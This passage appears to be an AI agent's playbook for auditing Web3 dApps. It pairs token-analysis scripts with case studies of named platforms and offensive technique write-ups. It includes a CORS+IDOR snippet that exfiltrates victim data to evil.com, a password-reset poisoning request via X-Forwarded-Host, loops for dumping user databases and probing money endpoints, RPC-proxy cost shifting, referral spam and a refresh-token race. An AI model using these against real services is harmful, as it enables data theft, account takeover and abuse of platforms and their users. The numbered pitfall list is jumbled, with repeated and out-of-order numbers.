RestartSec=10

[Install]
WantedBy=multi-user.target
EOF
sudo systemctl daemon-reload && sudo systemctl enable --now dev-monitor.service
```

### Key pitfalls
- Blockscout API returns 500 intermittently — script must handle gracefully and retry
- `seen_txs` set must persist across restarts (or reload initial deployments on startup)
- Contract creation detection: check BOTH `to==null` AND `created_contract` field
- For token alerts: query `/api/v2/tokens/{address}` to get name, symbol, holders, volume

## Token Analysis Pattern (Any EVM Chain)

When asked to analyze a token address, combine Blockscout + DexScreener for full picture:

### Step 1: Token basics from Blockscout
```bash
curl -sk "https://CHAIN.blockscout.com/api/v2/tokens/{ADDRESS}" | python3 -c "
import sys,json; d=json.load(sys.stdin)
print(f'Name: {d.get(\"name\")}')
print(f'Symbol: {d.get(\"symbol\")}')
print(f'Supply: {d.get(\"total_supply\")}')
print(f'Holders: {d.get(\"holders_count\")}')
print(f'Volume 24h: {d.get(\"volume_24h\")}')
"
```

### Step 2: Contract verification + source
```bash
curl -sk "https://CHAIN.blockscout.com/api/v2/smart-contracts/{ADDRESS}" | python3 -c "
import sys,json; d=json.load(sys.stdin)
print(f'Verified: {d.get(\"is_verified\")}')
print(f'Proxy: {d.get(\"proxy_type\")}')
impl = d.get('implementations',[])
for i in impl: print(f'Impl: {i.get(\"address_hash\")} ({i.get(\"name\")})')
abi = d.get('abi',[])
funcs = [i for i in abi if i.get('type')=='function']
print(f'Functions: {len(funcs)}')
"
```

### Step 3: Holder distribution
```bash
curl -sk "https://CHAIN.blockscout.com/api/v2/tokens/{ADDRESS}/holders" | python3 -c "
import sys,json; d=json.load(sys.stdin)
holders = d.get('items',[])
total = int(DENOMINATION)  # supply * 10^decimals
for h in holders[:10]:
    bal = int(h.get('value','0'))
    print(f'{h[\"address\"][\"hash\"][:20]}... | {bal/total*100:.2f}%')
top5 = sum(int(h.get('value','0')) for h in holders[:5])
print(f'Top 5: {top5/total*100:.2f}%')
"
```

### Step 4: Market data from DexScreener
```bash
curl -sk "https://api.dexscreener.com/latest/dex/tokens/{ADDRESS}" | python3 -c "
import sys,json; d=json.load(sys.stdin)
for p in d.get('pairs',[])[:5]:
    print(f'{p.get(\"dexId\")} | MC: \${p.get(\"marketCap\",0):,.0f} | Liq: \${p.get(\"liquidity\",{}).get(\"usd\",0):,.0f} | Vol: \${p.get(\"volume\",{}).get(\"h24\",0):,.0f} | 24h: {p.get(\"priceChange\",{}).get(\"h24\",\"?\")}%')
"
```

### Step 5: Creator/dev tracing
```bash
curl -sk "https://CHAIN.blockscout.com/api/v2/addresses/{ADDRESS}" | python3 -c "
import sys,json; d=json.load(sys.stdin)
print(f'Creator: {d.get(\"creator_address_hash\")}')
print(f'Creation tx: {d.get(\"creation_transaction_hash\")}')
# Trace creator chain until EOA
"
```

### Red flags to check
- Contract not verified → can't audit code
- Top holder > 20% (excluding LP pools) → rug risk
- Multiple pairs with huge price discrepancies → fragmented/manipulated
- -50%+ in 24h → massive dump
- Low liquidity relative to MC → easy to manipulate
- `creator_address_hash` = None → deployed via factory (harder to trace)

## DexScreener Creator Tracing (When Blockscout Fails)

When Blockscout returns `creator_address_hash: None` (common on Base chain), DexScreener is the fallback:

### Step 1: Get pair info from DexScreener
```bash
curl -sk "https://api.dexscreener.com/latest/dex/tokens/{TOKEN_ADDRESS}" | python3 -c "
import sys,json; d=json.load(sys.stdin)
for p in d.get('pairs',[])[:1]:
    info = p.get('info',{})
    for w in info.get('websites',[]):
        if 'creator' in w.get('label','').lower():
            print(f'Creator: {w[\"url\"]}')  # Usually Twitter profile
    for s in info.get('socials',[]):
        print(f'{s[\"type\"]}: {s[\"url\"]}')
"
```

### Step 2: Find other tokens by same creator
```bash
# Search for tokens by creator name/handle
curl -sk "https://api.dexscreener.com/latest/dex/search?q={CREATOR_NAME}" | python3 -c "
import sys,json; d=json.load(sys.stdin)
for p in d.get('pairs',[]):
    if any(w.get('url','').find('{CREATOR_NAME}') >= 0 for w in p.get('info',{}).get('websites',[])):
        print(f'{p[\"baseToken\"][\"symbol\"]} | {p[\"chainId\"]} | MC: \${p.get(\"marketCap\",0):,}')
"
```

### Step 3: Cross-reference with social platforms
- Check creator Twitter bio for wallet address
- Check Telegram group pinned messages
- Check website for CA or wallet info

### Key insight
DexScreener's `info.websites` with `label: "Creator"` is the most reliable way to link a token to its deployer when Blockscout has no creation data. This is especially common on Base chain where many contracts are unverified.

### Limitations
- Base chain Blockscout often returns `creator_address_hash: None` for unverified contracts
- Contract bytecode `0xef` = minimal contract (possible CREATE2 deployment)
- No transactions on Blockscout ≠ no activity (DexScreener may show trading)
- Etherscan V2 API requires paid plan for Base chain

## Support Files

- **references/privy-api-endpoints.md** — Complete Privy API endpoint map with attack patterns
- **references/case-study-greentown.md** — Real-world case study from GreenTown.social audit (v4, 2026-07-16) — includes deep contract source analysis, black-box proxy analysis, ERC1967 slot reading, curve math derivation, invalidated v2/v3 findings, honest severity assessment, ProxyAdmin owner chain
- **references/case-study-greentown-v5.md** — GreenTown v5 audit (2026-07-17) — 6 verified findings with PoC: mass user data leak, privyDID exposure, trade history leak, CORS localhost, no rate limiting. User-owned platform, honest severity assessment.
- **references/case-study-cancore.md** — Cancore.io 2026-07-25: Vite+Nest+Keycloak+Canton. BOLA `/tokens/balance/{anyParty}`, register→JWT no RL, Google OAuth→k8s DNS+localhost callback, live BlockPi keys in `config.js`, public OpenAPI/metrics. No unauth drain — severity honesty example.
- **references/case-study-cancore-round2.md** — Cancore round 2 (2026-09-04): RT rotation race (5-6/8 parallel refreshes win, reproducible), XFH accepted on forgot/resend (impact unproven — emails dead), email pipeline fully dead, on-chain HTLC audited CLEAN (CEI/lockKey/claim-gate all correct, owner EIP-7702 = trust assumption not bug), verified-solid surfaces list to skip on re-audit.
- **references/case-study-cancore-round3.md** — Cancore round 3 (2026-09-05): fund-layer matrix from an unverified insider — every money endpoint (htlc, canton-wallet, bridge, cbtc, external-party, wallet/operations) dies on partyId or email gates; error-message oracle technique (op-whitelist echo + param step-discovery); gate classification vocabulary; honest-verdict framing when the fund layer is solid.
- **references/case-study-ponsfamily.md** — PonsFamily 2026-09-17: Next.js launchpad IDOR on `/api/pons-profile?address=` exposing deployer claimable fees and launch history without auth; complete token/deployer enumeration via `/api/pons-launches`; rate-limiting bypass with delays; IPFS proxy SSRF test negative; honest severity assessment (MEDIUM-HIGH recon, not CRITICAL because no drain/ATO possible).
- **references/case-study-sharc.md** — Sharc.fun 2026-08-31: Arc memecoin launchpad. IDOR+CORS wildcard enabling cross-site data theft, trade history enumeration, points leaderboard dump, unauthenticated referral code generation, RPC proxy abuse. No smart contract vulns; SHARC token is clean ERC-20.
- **references/database-enumeration-poc.md** — Reusable PoC pattern for dumping dApp databases via unauthenticated pagination
- **references/tool-honesty-pitfalls.md** — Lessons on accurately describing tool capabilities (browser audit ≠ malware scanner)
- **templates/poc_template.py** — Python PoC template for Web3 dApp audits
- **scripts/nextjs-dapp-recon.sh** — Automated Next.js JS bundle recon (extracts API routes, secrets, contracts, RPC URLs from all chunks)
- **references/xss-browser-verification.md** — Cancore round 4 (2026-09-05): appName stored-XSS claim browser-tested and RETRACTED (React escape); full Playwright walkthrough, verdict matrix, device-flow phishing UI copy verified verbatim ("Nobody verified it")
- **scripts/xss_render_test.js** — Playwright XSS render verifier: UI login → fresh payload → dialog listener + DOM checks → verdict matrix
- **scripts/contract_state_reader.py** — Read smart contract state via web3.py (owner, fees, pause states, balances) — no foundry/cast needed
- **scripts/dev_monitor.py** — Dev wallet deploy monitor — polls Blockscout API, sends Telegram alerts on new token deployments

## Loaf Markets Case Study (2026-08-02)

### Recon Summary
- **Target:** `beta.loafmarkets.com` / `api.loafmarkets.com/api`
- **Auth:** Privy passwordless email OTP (`auth.privy.io/api/v1/passwordless/init|authenticate`)
- **App ID:** `cmpule8em00ql0cl8wfbj7pl3` (extracted from JS bundle)
- **API Key:** Bearer token from UI settings (different from Privy token)

### Key Technique: Privy Origin Header Requirement
When calling Privy endpoints directly, MUST include `Origin` header:
```bash
curl -s -X POST "https://auth.privy.io/api/v1/passwordless/init" \
  -H "privy-app-id: {APP_ID}" \
  -H "Origin: https://beta.loafmarkets.com" \
  -H "Content-Type: application/json" \
  -d '{"email":"user@example.com"}'
```
Without `Origin`: `403 missing_origin`. With correct Origin: `200 success`.

### API Structure Discovered
```
Base: https://api.loafmarkets.com/api
/competition                  → rounds, queueCount, fees
/competition/queue-position   → position, referralCount, boostPlaces
/competition/queue-position/card → image/jpeg queue card
/competition/payout-details   → POST, needs body object
/leaderboard                  → 404 when no active round
/leaderboard/card             → 404 when no active round
```

### Auth Token Distinction
- **Privy token** (`token` / `privy_access_token`) — for Privy auth endpoints only
- **API key** (`LOAF_API_KEY`) — for trading endpoints (`/api/orders/**`, `/api/info/**`)
- Tokens are NOT interchangeable. Privy token ≠ trading API key.

### Frontend-Only Endpoints
Several routes return 404 from direct API calls but work via frontend:
- `/auth/referral/validate` — referral code submission (frontend only)
- `/users/me` — user profile (requires different auth path)
- `/api/v1/users/me/accept_terms` — terms acceptance (frontend flow)

These likely use Privy SDK internal routing, not direct REST.

### Browser Automation Blocker
Chromium installed but times out after 120s on VPS. For SPA auth flows, use:
1. Direct API calls with proper headers (Origin, Referer)
2. Email OTP interception via IMAP
3. Manual browser on local machine for final UI steps

## RPC Proxy Abuse (Unauthenticated Backend RPC)

When a dApp exposes a JSON-RPC proxy without auth/rate-limit:

### What to test
```bash
# Basic reachability
curl -s -X POST "https://target.com/rpc" -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","method":"eth_chainId","params":[],"id":1}'

# Full block scrape (cost-shifting vector)
curl -s -X POST "https://target.com/rpc" -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["latest",true],"id":1}'

# Arbitrary contract reads (data harvesting)
curl -s -X POST "https://target.com/rpc" -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","method":"eth_call","params":[{"to":"0x...","data":"0x..."},"latest"],"id":1}'
```

### Impact
- **Cost shifting**: target pays for your RPC calls
- **Data harvesting**: scrape chain state at scale (balances, contract code, logs)
- **Potential DoS**: heavy usage can spike their RPC costs

### Severity: Low-Medium (info/cost risk, not direct fund loss unless combined with other bugs)

## IDOR + CORS = Cross-Site Data Exfiltration (Arc/Memecoin Launchpads)

When a dApp exposes user data endpoints without auth AND sets `access-control-allow-origin: *`, any malicious website the victim visits can silently scrape that data via browser `fetch()`.

### Attack pattern
```javascript
// On attacker's website (evil.com)
fetch('https://target.com/api/profile/0xVICTIM', { mode: 'cors' })
  .then(r => r.json())
  .then(data => navigator.sendBeacon('https://evil.com/collect', JSON.stringify(data)));
```

### Verification
```bash
# 1. Confirm CORS wildcard
curl -s -D - "https://target.com/api/endpoint" -H "Origin: https://evil.com" | \
  grep -i 'access-control-allow-origin'

# 2. Confirm IDOR (no auth required)
curl -s "https://target.com/api/profile/0xOTHER_USER" | head

# 3. Check CORS credentials exposure (more dangerous)
curl -s -X OPTIONS "https://target.com/api/endpoint" \
  -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: GET" \
  -H "Access-Control-Request-Headers: Authorization" | \
  grep -i 'access-control-allow-credentials'
```

### Severity
- **HIGH** when user data exposed: holdings, trade history, wallet addresses, profile
- **MEDIUM** when only public data exposed: leaderboard, platform stats
- **CRITICAL** when combined with auth-bearing responses exposed cross-origin

### Remediation
1. Remove CORS wildcard — restrict to `https://yourdomain.com`
2. Add auth to `/api/profile/:address`, `/api/points`, `/api/trades`
3. Require wallet signature before returning user-specific data

## Points/Referral System Abuse

Launchpad points/leaderboard systems often have unauthenticated endpoints that can be manipulated:

### Code generation without ownership proof
```bash
POST /api/points/code
{"address":"0xATTACKER"}
→ {"ok":true,"code":"abcd1234"}
```

### Referral spam
```bash
POST /api/points/refer
{"referee":"0xVICTIM","code":"abcd1234"}
→ {"ok":true}
```

### Impact
- Self-referrals usually don't credit points (verify with test), but code generation is unauthenticated
- Mass referral spam may not credit points but can pollute the system
- If backend validates only `code` without checking referrer ownership, attacker can use any user's code

### Test sequence
1. Generate code for attacker address
2. Submit referral for victim with attacker's code
3. Check if attacker points increased
4. Try using another user's address as referrer directly

### Public quest/reward endpoint enumeration
Some dApps expose quest/reward systems publicly without authentication:
```bash
GET /api/quests → 200 OK (public campaign data)
GET /api/quests?limit=999 → still returns capped results (check for pagination)
```
- Public quest data is usually **informational** (campaign names, descriptions)
- Flag as **LOW-MEDIUM** if no user-specific data returned
- Flag as **MEDIUM** if combined with no rate limiting (scraping/abuse risk)
- Always check for user-specific fields in the response (wallet addresses, completed quests, rewards)

## Platform Config Exposure

Launchpads often expose internal infrastructure via `/api/config`:

```json
{
  "factory": "0x...",
  "router": "0x...",
  "feeRouter": "0x...",
  "burnVault": "0x...",
  "pairFactory": "0x...",
  "ammTarget": "0x...",
  "univ3Target": "0x..."
}
```

### Impact
- Complete infrastructure map for attackers
- Enables targeted attacks on specific contracts
- Reveals fee collection addresses for monitoring

### Severity
- **MEDIUM** (info disclosure, not directly exploitable for fund loss)
- **HIGH** if combined with other vulns (e.g., if feeRouter has withdrawal function without auth)

## Admin Route Discovery in JS Bundles

Next.js/Rspack bundles may contain admin route paths:

```bash
# Search for admin/ops/internal paths
grep -oE '/(ops|admin|internal|debug)[^"'\''` ]+' /tmp/bundle.js | sort -u

# Common patterns
/ops-a19f3c7d
/internal
/internal/api
/api/admin
```

### Testing
```bash
# Test each discovered path
for path in $(grep -oE '/(ops|admin|internal|debug)[^"'\''` ]+' bundle.js | sort -u); do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com${path}")
  echo "$path → $code"
done
```

### Severity
- **INFORMATIONAL** if returns SPA HTML (no actual admin functions exposed)
- **MEDIUM** if returns data or has separate write endpoints

## Fund-Layer Matrix (attack money endpoints from an UNVERIFIED insider)

When the target gates money ops behind email-verification/onboarding and you hold an
unverified-but-authenticated account (e.g. via a verify bypass), DON'T just re-list
Low/Medium web findings — go straight at the money paths and classify each gate:

```bash
# Matrix-probe every money endpoint with the unverified JWT, record the EXACT error:
for ep in htlc htlc/swaps canton-wallet/prepare-command canton-wallet/bridge/mint \
  cbtc/deposit-address tokens/external-party/setup/prepare wallet/operations/prepare \
  auth/me/repair-party; do
  echo "$ep → $(curl -s -X POST "https://api.target.com/$ep" \
    -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{}' -w "|%{http_code}")"
done
```

**Gate classification vocabulary** (each error = a different escalation story):
- `Email not verified` → verify gate; if your bypass only faked the JWT claim and it
  still blocks, the backend checks the DB flag — claim-vs-DB mismatch matters.
- `partyId not found in JWT` / `User partyId not found in token` → onboarding gate.
  This is usually the REAL second-layer defense (chain identity minted only after
  onboarding). If every money endpoint dies here even after a verify bypass → the
  fund layer is solid; stop hunting and say so.
- `Insufficient role` → backend role check (solid). `Invalid LP service token` →
  separate service-token authz, user JWT useless.

**Error-message oracle (free schema discovery):**
1. Send `{"type":"zzz"}` to an operation dispatcher → the error often echoes the FULL
   supported operation whitelist (e.g. `tokens.send, tokens.withdraw, htlc.claim, wallet.topology`).
2. Send `{}` → validation errors list required params; fill them → next error reveals
   the next gate. 3-4 iterations map an endpoint completely without OpenAPI.

**Honest-verdict framing for "cari yang critical":** when the money matrix comes back
solid, lead with the definitive verdict (critical = none, proven by matrix), show the
matrix table as proof, and rank the highest-attainable findings (usually phishing-chain
High). Worked example: `references/case-study-cancore-round3.md`.

## Refresh Token Rotation Race (JWT sessions — any backend with rotation)

**Test:** fire 6-8 concurrent `POST /auth/refresh` with the SAME refresh token (threaded, not sequential). If >1 returns 200, rotation has a reuse window.

**What's exploitable vs not:**
- ✅ N duplicate VALID access JWTs (~1h each) from one stolen RT — amplifies any token-theft bug (XSS, log leak)
- ✅ "Logout all devices" won't kill the duplicate access tokens until expiry
- ❌ RT chain usually dies after the race (only one lineage survives) — do NOT claim permanent session farming without testing the minted RTs
- Rate MEDIUM-HIGH standalone; CRITICAL only when chained with a theft primitive. Keycloak-backed backends often fail via `Keycloak Refresh failed: 400 invalid_grant` on losers — race window is in the backend accept path.

## XSS Claim Verification — Browser Execution Is the Proof Bar

**Stored payload ≠ XSS.** A server storing raw `<img src=x onerror=...>` unsanitized is input hygiene (Low), not XSS. The proof bar is: payload EXECUTES in a real browser. React/Vue/Svelte escape text nodes by default — most modern SPAs render the payload as literal text.

### Render-path triage (read the bundle BEFORE writing the report)
- `children:"..."` (React text node) → ESCAPED — the claim will fail a browser test
- `dangerouslySetInnerHTML:{__html:...}` → potentially real — check what feeds `__html` (NOTE: react-dom's own internal switch statement contains this string; grep context, never just presence — Cancore's 3 hits were ALL react-dom internals)
- Attribute assignment `href:{...}` / `src:{...}` → check for `javascript:` / unvalidated schemes
- i18next `escapeValue:!1` in the init config is a RED HERRING in React apps — React escapes at the DOM level regardless. Do not cite it as the vulnerability.

### Definitive Playwright test
1. Real UI login FIRST (session persists in browser localStorage; API `fetch` via `page.evaluate` from `about:blank` fails CORS — don't inject tokens)
2. THEN create a FRESH payload — mind expiry windows (Cancore userCode = 600s; a UI login eats 30-60s; the first execution run failed with "Unknown or expired code" because the payload was created before login)
3. `page.on('dialog', d => { fired = true; d.dismiss() })` — alert() proof
4. DOM checks: `document.querySelectorAll('img[src="x"]').length`, `document.body.innerText.includes('<img')`, `document.body.innerHTML.includes('<img src="x"')`
5. Verdict matrix:
   - dialog fired → XSS CONFIRMED
   - img element present, no dialog → HTML injection (re-rate honestly)
   - raw tag visible in `innerText` only → ESCAPED → RETRACT, re-rate as hygiene (Low)
   - payload absent → wrong render surface; locate where it actually renders

Script: `scripts/xss_render_test.js` · Full walkthrough: `references/xss-browser-verification.md`

**Pre-submission embarrassment check (user-driven):** before finalizing any report ask "does this survive a triager opening devtools for 30 seconds?" Verify every finding at the highest-fidelity layer available: browser for rendering claims, reproducible parallel runs for race conditions, readable inbox for email claims. One retracted finding poisons the credibility of all the real ones.

## X-Forwarded-Host Link Poisoning (password reset / email verification)

Classic password-reset poisoning via proxy-trusting headers:
```bash
curl -X POST https://target.com/auth/forgot-password \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-Host: evil.example' -H 'X-Forwarded-Proto: https' \
  -d '{"email":"victim@example.com"}'
```
- `Host:` swap usually dies at Cloudflare (403); XFH often passes through to the app.
- Backend that builds email links from XFH sends the victim an attacker-domain reset link → ATO.
- **Proof bar:** must show the actual link in a readable inbox, or state "injection accepted, impact unproven." If emails never arrive (dead pipeline), that's itself a MEDIUM finding (permanent lockout on forgot-password).

## Email Deliverability Gate (test BEFORE chasing email-gated flows)

Request a verification or reset email to an inbox YOU control and can read (gmail via IMAP/himalaya works). Check INBOX + Spam + All Mail over ~10 min with patience (45-60s gaps). If nothing arrives after 3-4 attempts: the pipeline is dead → (1) all email-gated exploit chains are unverifiable, say so; (2) forgot-password = permanent lockout = MEDIUM finding. Minor sibling: 429 limiter bodies often leak internal `retryAfter` countdowns.

## Trade History Enumeration

Trade endpoints often allow dumping entire trade history:

```bash
GET /api/tokens/{token_address}/trades?offset=0&limit=100
```

### Impact
- Complete whale tracking database
- MEV front-running target list
- User behavior analysis
- Combined with profile IDOR, reveals full user trading patterns

### Severity
- **MEDIUM-HIGH** (privacy breach, enables targeted attacks)
- **HIGH** if combined with user identification (wallet addresses linked to trade data)

## Pitfalls

1. **Don't assume 404 = no endpoint** — 400/401/405 mean endpoint EXISTS
2. **Privy auth requires Origin header** — `auth.privy.io` returns 403 `missing_origin` without `Origin: https://target.com`
3. **`eth_getBalance` on ERC-20 token address returns 0** — token balances require `balanceOf(address)` via `eth_call` to the token contract, not `eth_getBalance` to the token address. `eth_getBalance` only returns native gas balance. If a token address shows 0 via `eth_getBalance`, that's expected — doesn't mean the address holds no tokens.
4. **GoPlus API for quick token telemetry** — `https://api.gopluslabs.io/api/v1/token_security/{chain_id}?contract_addresses=0x...` returns buy_tax, sell_tax, transfer_tax, holder_count, lp_holders, is_open_source, owner_address, is_in_dex. Note: NOT all fields are returned for every token. Missing fields (`is_mintable`, `is_proxy`, `is_honeypot`) = data gap, not a clean bill of health. Absence of these fields is itself a caveat, not a verification.
5. **Leaderboard/points endpoints leak full user dataset** — endpoints like `/api/points`, `/api/leaderboard` often return wallet addresses, points breakdowns, trade counts, and rankings for ALL users without authentication. Test for pagination/cursor abuse to dump entire database. Rate as MEDIUM-HIGH when wallet addresses + behavioral data are exposed.
2. **Privy App ID is NOT a secret** — it's public by design, but config shouldn't be queryable
52. **Enterprise bot protection blocks standard headless approaches** — Sites with Vercel Security Checkpoint + JWT auth + browser fingerprinting (Code 21) cannot be bypassed with Playwright/Selenium headless. Multi-layer protection includes: (1) Vercel checkpoint with Web Worker challenge, (2) JWT tokens with ~1hr expiry, (3) Browser fingerprinting detecting headless flags, (4) API session context validation. When all attempts fail (8+ different bypass methods), the honest answer is "manual browser access required" not "keep trying variations." User frustration signal: "Jangan sampai itu expired" (don't let it expire) after repeated token expiration.
3. **Embedded wallets store keys server-side** — private key never reaches client
4. **Account merge is the #1 attack vector** — always check `merge_accounts_by_email`
5. **Browser tools may timeout on SPA sites** — use curl for initial recon
6. **"Remediation Applied" ≠ "Remediation Verified"** — always re-audit. Previous case study claimed fixes were applied but v2 audit confirmed NONE were. Verify with live requests, not trust.
7. **baseUrl+ regex beats manual fuzzing** — extracting `baseUrl+"api/..."` from JS bundles reveals the complete backend route map. Manual path guessing finds ~6 endpoints; JS extraction finds 60+.
8. **Unauthenticated data endpoints are the #1 backend risk** — search/user/trade/feed endpoints often return 200 without auth, leaking wallet addresses, privyDIDs, and trade data for ALL users. Always mass-probe every JS-discovered route unauthenticated.
9. **localhost in allowed_domains is a prod vulnerability** — not just a dev nuisance. Combined with `allow-credentials: true`, any local process can make authenticated cross-origin requests.
10. **Don't overclaim config exposure as CRITICAL** — Privy App ID and WC Project IDs are public by design. Reporting them as CVSS 9.8 gets your audit rejected. Focus on actual data leaks and business logic bugs.
11. **When something ISN'T exploitable, say so** — if you trace all code paths and find the implementation is correct (e.g., launch fee enforced on all 4 entry points), admit it. Honesty builds trust; overclaiming destroys it.
12. **Smart contract source code is gold** — always fetch verified source from Blockscout/Etherscan. The contract's business logic (pause checks, access control, fee splits) reveals bugs that ABI-only analysis misses.
13. **Compare related functions** — buy() vs sell(), create() vs modify(), withdraw variants. Missing access control or pause checks on one but not the other = real business logic bug.
14. **Pagination is a data leak vector** — leaderboard/feed/trade endpoints with cursor pagination can dump the entire database. Test: paginate 5+ pages, count unique entries, check for rate limits.
15. **Limit parameter abuse** — test `limit=9999`, `limit=-1`, `limit=0`. Even if capped (e.g., max 100), the cap itself tells you the max batch size for enumeration.
16. **keccak256 ≠ sha3_256 in Python** — `hashlib.new('sha3_256')` is NIST SHA-3, NOT Ethereum's keccak256. They produce different hashes. Use `from Crypto.Hash import keccak; keccak.new(digest_bits=256)` or `pysha3` for correct Ethereum function selectors. Wrong selectors = empty/error responses from `eth_call`.
17. **sell() bypassing buysPaused is usually BY DESIGN** — trading halts stop NEW buys, not exits. If both contract versions (V1 and V3) agree on this pattern, it's intentional. Preventing exits during a buy-freeze would be the real vulnerability. Verify intent before reporting.
18. **Public functions sending to fixed addresses are safe** — `withdrawTreasuryFees()` without `onlyOwner` looks dangerous, but if funds go to a fixed `treasury` address (not `msg.sender`), anyone calling it just forces fee distribution. Always check DESTINATION, not just caller identity.
19. **CORS config presence ≠ runtime vulnerability** — localhost in Privy `allowed_domains` doesn't mean the API actually reflects CORS headers for localhost origin. Always test with curl: send `Origin: http://localhost:3000` and check if `access-control-allow-origin` is returned. Many backends override Privy's CORS config with their own middleware.
20. **Overclaiming severity is worse than missing a bug** — every CRITICAL you claim that gets dismissed (Privy App ID, WC Project ID, CORS "misconfiguration") reduces trust in ALL your findings. If you're unsure, rate it MEDIUM or INFORMATIONAL with evidence, not CRITICAL without PoC.
21. **When multiple contract versions agree, it's design not a bug** — if V1 and V3 both implement `sell()` without `buysPaused` check, this is intentional consistency, not a repeated oversight.
22. **Read ERC1967 storage slots directly** — `eth_getStorageAt(proxy, IMPLEMENTATION_SLOT, "latest")` and `eth_getStorageAt(proxy, ADMIN_SLOT, "latest")` are more reliable than calling `implementation()` or `admin()` functions. These may not exist or be routed differently via delegatecall. Slots: `0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc` (impl) and `0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103` (admin).
23. **Always re-verify CORS behavior** — a prior session's CORS findings may be stale after backend redeploy or middleware changes. Always send `Origin:` headers and check actual `access-control-allow-origin` responses. Previous session said "CORS properly configured" but re-testing showed localhost IS reflected with credentials.
24. **Black-box proxy analysis when implementation is unverified** — extract bytecode → find JUMPI patterns → enumerate function selectors → match against known signatures (friend.tv, OZ, ERC20) → test each with `eth_call`. 93 selectors with only 9 identified = massive unauditable attack surface. This alone is a HIGH finding.
29. **Check ProxyAdmin owner separately from contract owner** — the proxy admin contract has its OWN owner, distinct from the proxied contract's `owner()`. If ProxyAdmin owner is an EOA, they can upgrade the implementation and drain all proxy funds. Always check BOTH: `eth_call(proxy, owner())` AND `eth_call(proxyAdmin, owner())`.
30. **Derive bonding curve math from on-chain reads** — call `getBuyPrice(subject, 1)` through `getBuyPrice(subject, N)`, compute marginal prices, check ratios. If 1.00, 2.25, 4.00, 6.25, 9.00 → quadratic (i+1)² pattern. Use to check edge cases like sell price at supply=0 and precision loss at small values.
31. **0 transactions ≠ 0 risk** — a contract can hold significant ETH (5.72 ETH in GreenTown Keys) with zero transactions. ETH may have been sent directly. Funds are still at risk via proxy upgrade or owner functions. Don't dismiss contracts with no activity.
32. **Multiple EOA owners = multiple attack surfaces** — different contracts may have different EOA owners. Compromise of ANY key loses that contract's funds. In GreenTown: V1 owner (0xd172) controls 2.35 ETH, Keys owner (0x86e1) controls 5.72 ETH. Both need multisig migration independently.
39. **Blockscout API returns 500 intermittently** — some addresses (especially high-traffic or recently deployed) trigger 500 errors. Script must retry with backoff (2s, 4s, 6s) and not crash. Verified manually that the same endpoint works minutes later — it's transient, not permanent.
40. **Token address ≠ dev wallet address** — when user gives a token CA and asks "analyze this dev", they mean the deployer of that token, not the token contract itself. Always trace `creator_address_hash` from the token contract to find the actual dev EOA.
41. **Use scripts/evm-dev-monitor.py for dev monitoring** — reference implementation with multi-wallet support, retry/backoff for 500 errors, Telegram alerts, and automatic initial deployment loading. Adapt CHAIN_ID and BLOCKSCOUT_API for target chain.
42. **Base chain Blockscout often returns creator_address_hash: None** — unverified contracts on Base frequently have no creation info. Use DexScreener's `info.websites` with `label: "Creator"` as fallback to link token to deployer Twitter/social.
43. **Base chain contract bytecode `0xef` = minimal contract** — very short bytecode indicates CREATE2 deployment from factory or minimal proxy. Cannot enumerate functions from bytecode alone. Use DexScreener pair info instead.
44. **Etherscan V2 API requires paid plan for Base chain** — free tier returns "Free API access is not supported for this chain." Use Blockscout API or DexScreener instead.
45. **Token with 0 transactions on Blockscout ≠ no activity** — DexScreener may show $1M+ volume while Blockscout shows 0 transfers. This happens when transactions are indexed differently. Always cross-reference multiple data sources.
46. **Vite/runtime `config.js` is recon priority-0** — Many prod SPAs inject `window.__ENV__` / `__CANCORE_ENV__` via non-hashed `/config.js` (no-store). Always curl it before JS mining; it often holds API bases, RPC keys, WC/PostHog IDs, stage flags.
47. **OpenAPI `security: []` ≠ runtime unauth** — Nest/Swagger may omit bearer on routes that still enforce guards. Always probe live (401/403). Conversely, JS may list 200+ admin routes missing from `/api-json` — diff JS paths vs OpenAPI.
48. **Register→JWT before email verify** — If `/auth/register` returns access+refresh tokens while `emailVerified:false`, test every read API with that JWT. Cancore: BOLA balances worked; orders blocked. Also compare JWT claim `email_verified` vs API field — mismatches mean some layers trust the wrong signal.
49. **BOLA on `/resource/{id}` balance/position endpoints** — After any auth, try *other* partyIds/userIds/vaultIds from fee-config, `/info`, logs, or explorer — not only "list all users" IDOR. Treasury/venue party reads are HIGH even without transfer.
50. **OAuth start Location header is gold** — `GET /auth/google/start -I` (and siblings) can leak internal IdP URLs (`*.svc.cluster.local`), wrong `redirect_uri` (localhost), client_ids, realms. One request; do it early.
51. **Public `/metrics` + `/health` on trading APIs** — Prometheus may expose hot-wallet gauges, cost counters, process start time; health may say `releaseChannel:dev` on prod. Not CRITICAL alone; strong recon + hygiene finding.
33. **sell price = 0 at supply = 0 is CORRECT, not a bug** — in bonding curve contracts (friend.tv style), when no keys exist for a subject, you can't sell what doesn't exist. The sell price should become positive once supply > 0. Don't report this as "first buyer funds trapped" without verifying sell price at supply=1+.
34. **Cursor pagination = full database dump vector** — any API endpoint with `nextCursor` can be paginated to exhaustion. Test: make 5+ sequential requests using the returned cursor, count unique entries. In GreenTown, `/api/leaderboard?sort=points` dumps all 16,920 users with wallet addresses. Always check if pagination has rate limits or caps.
35. **PrivyDID is sensitive data — flag leaks** — the `privyDID` field in user profiles is the Privy decentralized identifier. Combined with `merge_accounts_by_email=true`, it enables account takeover chains. If an endpoint returns privyDID unauthenticated, rate it CRITICAL, not MEDIUM.
36. **Platform stats endpoint = free recon** — `/api/platform/stats` often returns exact user count, TVL, and volume without auth. Use for targeting: "16,920 users, 5.22 ETH TVL" tells an attacker the prize size. Rate as MEDIUM (info leak for reconnaissance).
37. **JS bundle baseUrl+ extraction beats manual fuzzing 5x** — Next.js apps bundle API client classes with `baseUrl+"api/..."` concatenation. Extract all matches from JS chunks: `grep -oP 'baseUrl\+?"(api/[^"]+)"' *.js`. This finds 60+ routes vs ~12 from manual path guessing. Always do this as Step 1 of backend recon.
